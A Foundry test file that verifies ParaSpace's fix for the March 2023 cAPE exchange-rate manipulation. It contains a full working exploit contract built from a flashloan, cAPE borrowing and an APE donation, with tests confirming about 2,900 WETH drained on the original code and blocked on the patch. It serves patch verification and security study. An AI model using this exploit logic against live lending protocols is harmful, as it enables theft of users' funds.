// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the ParaSpace cAPE exchange-rate manipulation (Mar 2023).
//
// The fix (patch/fix.diff) is ParaSpace's own "Fix cape exchange rate (#352)":
// AutoCompoundApe prices cAPE from a tracked `stakingBalance` (changed only by its own
// stake/unstake calls) instead of the live ApeCoinStaking.addressPosition(cAPE), which
// anyone can raise with depositApeCoin(amount, cAPE). The patched runtime in
// patch/runtime/<address>.hex is built by crypto-training's scripts/build-poc-patch.mjs
// with the on-chain compiler settings, immutables carried over.
//
// The new `stakingBalance` slot must be initialised once when the code is upgraded.
// ParaSpace did this with an admin call, rebaseFromApeCoinStaking(). An etched runtime
// cannot run that migration in the Playground, so the patch initialises the slot itself
// on the first deposit()/withdraw()/harvestAndCompound() (reading cAPE's position once,
// as rebaseFromApeCoinStaking() does); until then cAPE is priced as before.
// _applyPatch() only etches the code, exactly like the Playground's Patched mode.
//
// The attacker below is the Playground's synthetic copy of the PoC's ContractTest/Slave
// (scripts/poc-configs/synthetic/Paraspace.sol), deployed with CREATE2 because the
// original test's CREATE addresses collide with code in the fork state.
//
// Run: _shared/run_poc.sh 2023-03-paraspace_exp --match-path test/paraspace_patch.sol -vv

interface IToken {
    function totalSupply() external view returns (uint256);
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
    function withdraw(uint256 wad) external;
}

interface IParaProxy {
    function supply(address asset, uint256 amount, address onBehalfOf, uint16 referralCode) external;
    function borrow(address asset, uint256 amount, uint16 referralCode, address onBehalfOf) external;
}

interface IAPEStaking {
    function depositApeCoin(uint256 _amount, address _recipient) external;
}

interface IAaveFlashloanSimple {
    function flashLoanSimple(
        address receiverAddress,
        address asset,
        uint256 amount,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface Uni_Router_V3 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    struct ExactOutputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountOut;
        uint256 amountInMaximum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
    function exactOutputSingle(ExactOutputSingleParams calldata params)
        external
        payable
        returns (uint256 amountIn);
}

contract ParaspaceExploit {
    IToken wstETH = IToken(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0);
    IToken cAPE = IToken(0xC5c9fB6223A989208Df27dCEE33fC59ff5c26fFF);
    IToken APE = IToken(0x4d224452801ACEd8B2F0aebE155379bb5D594381);
    IToken USDC = IToken(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IToken WETH = IToken(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IParaProxy ParaProxy = IParaProxy(0x638a98BBB92a7582d07C52ff407D49664DC8b3Ee);
    Uni_Router_V3 Router = Uni_Router_V3(0xE592427A0AEce92De3Edee1F18E0157C05861564);
    IAPEStaking APEStaking = IAPEStaking(0x5954aB967Bc958940b7EB73ee84797Dc8a2AFbb9);
    IAaveFlashloanSimple AaveFlashloan = IAaveFlashloanSimple(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);

    function run() external {
        AaveFlashloan.flashLoanSimple(
            address(this), address(wstETH), 47_352_823_905_004_708_422_332, new bytes(0), 0
        );
    }

    function executeOperation(
        address asset,
        uint256 amount,
        uint256 premium,
        address initiator,
        bytes calldata params
    ) external returns (bool) {
        cAPE.approve(address(ParaProxy), type(uint256).max);
        for (uint256 i = 0; i < 8; i++) {
            Slave _slave = new Slave();
            if (i == 6) {
                wstETH.transfer(address(_slave), 3_676_225_912_400_376_673_786);
                _slave.remove(1_120_000_000_000_000_000_000_000);
            } else {
                wstETH.transfer(address(_slave), 6_039_513_998_943_475_964_078);
                _slave.remove(1_840_000_000_000_000_000_000_000);
            }
            if (i != 7) {
                ParaProxy.supply(address(cAPE), cAPE.balanceOf(address(this)), address(this), 0);
            }
        }
        SwapwstETHToAPE();
        cAPE.withdraw(cAPE.balanceOf(address(this)));
        APE.approve(address(APEStaking), type(uint256).max);
        APEStaking.depositApeCoin(APE.balanceOf(address(this)), address(cAPE));
        ParaProxy.borrow(address(wstETH), 44_952_823_905_004_708_422_332, 0, address(this));
        ParaProxy.borrow(address(USDC), 7_200_000_000_000, 0, address(this));
        ParaProxy.borrow(address(WETH), 1_200_000_000_000_000_000_000, 0, address(this));
        WETH_USDCTowstETH(amount, premium);
        return true;
    }

    function SwapwstETHToAPE() internal {
        wstETH.approve(address(Router), type(uint256).max);
        Uni_Router_V3.ExactInputSingleParams memory _var4 = Uni_Router_V3.ExactInputSingleParams({
            tokenIn: address(wstETH),
            tokenOut: address(WETH),
            fee: 500,
            recipient: address(this),
            deadline: block.timestamp + 1000,
            amountIn: 1_400_000_000_000_000_000_000,
            amountOutMinimum: 1_300_000_000_000_000_000_000,
            sqrtPriceLimitX96: 0
        });
        Router.exactInputSingle(_var4);
        WETH.approve(address(Router), type(uint256).max);
        Uni_Router_V3.ExactInputSingleParams memory _var6 = Uni_Router_V3.ExactInputSingleParams({
            tokenIn: address(WETH),
            tokenOut: address(APE),
            fee: 3000,
            recipient: address(this),
            deadline: block.timestamp + 1000,
            amountIn: WETH.balanceOf(address(this)),
            amountOutMinimum: 480_000_000_000_000_000_000_000,
            sqrtPriceLimitX96: 0
        });
        Router.exactInputSingle(_var6);
    }

    function WETH_USDCTowstETH(uint256 amount, uint256 premium) internal {
        USDC.approve(address(Router), type(uint256).max);
        Uni_Router_V3.ExactInputSingleParams memory _var9 = Uni_Router_V3.ExactInputSingleParams({
            tokenIn: address(USDC),
            tokenOut: address(WETH),
            fee: 500,
            recipient: address(this),
            deadline: block.timestamp + 1000,
            amountIn: USDC.balanceOf(address(this)),
            amountOutMinimum: 4_042_105_262,
            sqrtPriceLimitX96: 0
        });
        Router.exactInputSingle(_var9);
        wstETH.approve(address(AaveFlashloan), 47_376_500_316_957_210_776_543);
        Uni_Router_V3.ExactOutputSingleParams memory _var11 = Uni_Router_V3.ExactOutputSingleParams({
            tokenIn: address(WETH),
            tokenOut: address(wstETH),
            fee: 500,
            recipient: address(this),
            deadline: block.timestamp + 1000,
            amountOut: 47_376_500_316_957_210_776_543 - wstETH.balanceOf(address(this)),
            amountInMaximum: 2_675_071_643_612_383_606_774,
            sqrtPriceLimitX96: 0
        });
        Router.exactOutputSingle(_var11);
    }

    receive() external payable {}
}

contract Slave {
    IToken wstETH = IToken(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0);
    IToken cAPE = IToken(0xC5c9fB6223A989208Df27dCEE33fC59ff5c26fFF);
    IParaProxy ParaProxy = IParaProxy(0x638a98BBB92a7582d07C52ff407D49664DC8b3Ee);
    address owner;

    constructor() {
        owner = msg.sender;
        wstETH.approve(address(ParaProxy), type(uint256).max);
    }

    function remove(uint256 _amountOfShares) external {
        ParaProxy.supply(address(wstETH), wstETH.balanceOf(address(this)), address(this), 0);
        ParaProxy.borrow(address(cAPE), _amountOfShares, 0, address(this));
        cAPE.transfer(owner, cAPE.balanceOf(address(this)));
    }
}

interface ICApe {
    function owner() external view returns (address);
    function deposit(address onBehalf, uint256 amount) external;
    function withdraw(uint256 amount) external;
    function balanceOf(address account) external view returns (uint256);
    function getPooledApeByShares(uint256 sharesAmount) external view returns (uint256);
    function harvestAndCompound() external;
    function stakingBalance() external view returns (uint256);
}

interface IApeStakingView {
    function addressPosition(address) external view returns (uint256 stakedAmount, int256 rewardsDebt);
}

contract ParaspacePatchTest is Test {
    address constant CAPE_IMPL = 0x6E9C04dB7d0373E577570e82A847A3Ab6781E19A;
    ICApe constant CAPE = ICApe(0xC5c9fB6223A989208Df27dCEE33fC59ff5c26fFF);
    IToken constant APE = IToken(0x4d224452801ACEd8B2F0aebE155379bb5D594381);
    IToken constant WETH = IToken(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IToken constant VDEBT_WSTETH = IToken(0xCA76D6D905b08e3224945bFA0340E92CCbbE5171);
    IToken constant VDEBT_USDC = IToken(0x1B36ad30F6866716FF08EB599597D8CE7607571d);
    IToken constant VDEBT_WETH = IToken(0x87F92191e14d970f919268045A57f7bE84559CEA);
    IApeStakingView constant APE_STAKING = IApeStakingView(0x5954aB967Bc958940b7EB73ee84797Dc8a2AFbb9);
    string constant PATCHED_RUNTIME = "patch/runtime/0x6e9c04db7d0373e577570e82a847a3ab6781e19a.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 16_845_558);
        vm.label(address(CAPE), "cAPE");
        vm.label(CAPE_IMPL, "AutoCompoundApe");
    }

    function _applyPatch() internal {
        vm.etch(CAPE_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The local fork state only holds the storage slots the attack tx touched, so cAPE's
    /// APE allowance to ApeCoinStaking (set to max in initialize()) reads as 0 here.
    /// Restore it as on mainnet so cAPE can stake.
    function _restoreStakingAllowance() internal {
        vm.prank(address(CAPE));
        APE.approve(address(0x5954aB967Bc958940b7EB73ee84797Dc8a2AFbb9), type(uint256).max);
    }

    function _deployAttacker() internal returns (ParaspaceExploit) {
        return new ParaspaceExploit{salt: bytes32(uint256(0x5a5e))}();
    }

    function test_vulnerable_borrowsAgainstDonatedApe() public {
        ParaspaceExploit attacker = _deployAttacker();
        attacker.run();
        uint256 profit = WETH.balanceOf(address(attacker));
        emit log_named_decimal_uint("attacker WETH after the attack", profit, 18);
        emit log_named_decimal_uint("attacker wstETH debt left on ParaSpace", VDEBT_WSTETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("attacker USDC debt left on ParaSpace", VDEBT_USDC.balanceOf(address(attacker)), 6);
        assertGt(profit, 2_900 ether, "attack drains ~2,906 WETH");
        assertEq(VDEBT_WSTETH.balanceOf(address(attacker)), 44_952_823_905_004_708_422_332);
        assertEq(VDEBT_USDC.balanceOf(address(attacker)), 7_200_000_000_000);
    }

    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 rateBefore = CAPE.getPooledApeByShares(1e27);
        uint256 debtWstBefore = VDEBT_WSTETH.totalSupply();
        uint256 debtUsdcBefore = VDEBT_USDC.totalSupply();
        uint256 debtWethBefore = VDEBT_WETH.totalSupply();

        ParaspaceExploit attacker = _deployAttacker();
        // The first post-donation borrow fails ParaSpace's health check:
        // Errors.COLLATERAL_CANNOT_COVER_NEW_BORROW = "36".
        vm.expectRevert(bytes("36"));
        attacker.run();

        assertEq(WETH.balanceOf(address(attacker)), 0, "no WETH extracted");
        assertEq(VDEBT_WSTETH.totalSupply(), debtWstBefore, "no wstETH borrowed");
        assertEq(VDEBT_USDC.totalSupply(), debtUsdcBefore, "no USDC borrowed");
        assertEq(VDEBT_WETH.totalSupply(), debtWethBefore, "no WETH borrowed");
        assertEq(CAPE.getPooledApeByShares(1e27), rateBefore, "cAPE rate unchanged");
        emit log_named_decimal_uint("cAPE APE per 1e27 shares (unchanged)", rateBefore, 18);
    }

    /// A donation to cAPE's staking position moves the rate on the original code and
    /// does not move it on the patched code.
    function test_patched_donationDoesNotMoveRate() public {
        address donor = makeAddr("donor");
        deal(address(APE), donor, 2_332_214 ether);

        uint256 snap = vm.snapshotState();
        uint256 r0 = CAPE.getPooledApeByShares(1e27);
        vm.startPrank(donor);
        APE.approve(address(0x5954aB967Bc958940b7EB73ee84797Dc8a2AFbb9), type(uint256).max);
        IAPEStaking(0x5954aB967Bc958940b7EB73ee84797Dc8a2AFbb9).depositApeCoin(2_332_214 ether, address(CAPE));
        vm.stopPrank();
        uint256 r1 = CAPE.getPooledApeByShares(1e27);
        emit log_named_decimal_uint("original: rate before donation", r0, 18);
        emit log_named_decimal_uint("original: rate after donation", r1, 18);
        assertGt(r1, r0, "original code: the donation raises the rate");
        vm.revertToState(snap);

        _applyPatch();
        uint256 p0 = CAPE.getPooledApeByShares(1e27);
        assertEq(p0, r0, "upgrade keeps the pre-upgrade rate");
        // First state-changing call after the upgrade initialises stakingBalance.
        _restoreStakingAllowance();
        CAPE.harvestAndCompound();
        (uint256 position, ) = APE_STAKING.addressPosition(address(CAPE));
        assertEq(CAPE.stakingBalance(), position, "stakingBalance initialised to cAPE's own stake");
        p0 = CAPE.getPooledApeByShares(1e27);
        assertApproxEqAbs(p0, r0, 1, "initialisation keeps the rate");
        vm.startPrank(donor);
        APE.approve(address(0x5954aB967Bc958940b7EB73ee84797Dc8a2AFbb9), type(uint256).max);
        IAPEStaking(0x5954aB967Bc958940b7EB73ee84797Dc8a2AFbb9).depositApeCoin(2_332_214 ether, address(CAPE));
        vm.stopPrank();
        assertEq(CAPE.getPooledApeByShares(1e27), p0, "patched code: donation ignored");
    }

    /// Honest users can still deposit APE into cAPE and withdraw it, and the tracked
    /// stake follows cAPE's own staking.
    function test_patched_depositWithdrawStillWork() public {
        _applyPatch();
        _restoreStakingAllowance();
        address user = makeAddr("user");
        deal(address(APE), user, 1_000 ether);
        (uint256 staked0, ) = APE_STAKING.addressPosition(address(CAPE));
        assertEq(CAPE.stakingBalance(), 0, "not initialised before the first call");

        vm.startPrank(user);
        APE.approve(address(CAPE), type(uint256).max);
        CAPE.deposit(user, 1_000 ether);
        uint256 bal = CAPE.balanceOf(user);
        assertApproxEqAbs(bal, 1_000 ether, 1e6, "cAPE balance = deposited APE");
        (uint256 position, ) = APE_STAKING.addressPosition(address(CAPE));
        assertEq(CAPE.stakingBalance(), position, "tracked stake = cAPE's own position");
        assertGt(CAPE.stakingBalance(), staked0, "deposit was staked");

        CAPE.withdraw(bal);
        vm.stopPrank();
        assertApproxEqAbs(APE.balanceOf(user), 1_000 ether, 1e6, "user gets the APE back");
        emit log_named_decimal_uint("user APE after deposit+withdraw", APE.balanceOf(user), 18);
    }
}
